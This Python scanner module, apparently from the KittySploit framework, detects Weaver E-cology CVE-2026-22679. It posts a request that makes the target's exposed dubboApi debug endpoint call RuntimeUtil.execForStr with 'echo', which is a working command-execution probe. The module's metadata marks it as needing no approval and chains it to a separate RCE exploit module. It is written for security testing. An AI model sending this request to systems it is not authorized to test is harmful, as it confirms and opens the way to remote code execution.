#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Weaver E-cology Dubbo debug RCE surface (CVE-2026-22679)."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_PATH = (
    "/papi/esearch/data/devops/dubboApi/debug/method"
    "?interfaceName=cn.hutool.core.util.RuntimeUtil&methodName=execForStr"
)


class Module(Scanner, Http_client):
    __info__ = {
        "name": "Weaver E-cology CVE-2026-22679 surface",
        "description": (
            "Detects exposed dubboApi debug endpoint. "
            "RCE proof is in the exploit module."
        ),
        "author": ["KittySploit Team"],
        "severity": "critical",
        "cve": "CVE-2026-22679",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-22679"],
        "tags": ["web", "scanner", "weaver", "ecology", "cve-2026-22679"],
        "agent": {
            "risk": "passive",
            "effects": ["network_probe"],
            "expected_requests": 1,
            "reversible": True,
            "approval_required": False,
            "produces": ["tech_hints"],
            "chain": {
                "suggested_followups": [
                    "exploits/multi/http/weaver_ecology_cve_2026_22679_rce",
                ],
            },
        },
    }

    def run(self):
        r = self.http_request(
            "POST",
            _PATH,
            headers={"Content-Type": "application/json"},
            data='[["echo"]]',
            allow_redirects=False,
        )
        if r and int(r.status_code or 0) == 200:
            ct = str(r.headers.get("Content-Type", "")).lower()
            if "json" in ct:
                self.set_info(
                    severity="critical",
                    cve="CVE-2026-22679",
                    reason="Weaver dubboApi debug endpoint responds",
                    confidence="medium",
                )
                return True
        return False